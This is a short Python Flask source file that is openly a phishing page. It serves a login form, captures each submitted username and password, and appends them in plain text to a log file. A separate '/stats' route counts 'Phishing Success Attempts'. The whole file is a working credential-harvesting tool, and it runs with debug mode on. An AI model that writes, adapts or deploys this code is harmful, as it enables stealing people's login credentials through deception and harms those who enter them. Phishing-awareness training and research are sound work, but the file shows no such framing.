from flask import Flask, render_template,request
import json
from datetime import datetime

app = Flask(__name__)

@app.route('/', methods=["GET", "POST"])
def phishing_page():
    if request.method == "POST":
        username = request.form["username"]
        password = request.form["password"]

        with open("logs.txt", "a") as f:
            f.write(f"{datetime.now()} | USER:{username} | CREDENTIALS: {password}\n")

        return render_template("success.html")
    
    return render_template("login.html")

@app.route("/stats")
def stats():
    with open("logs.txt", "r") as f:
        attempts= len(f.readlines())

    return f"Phishing Success Attempts: {attempts}"


app.run(debug=True)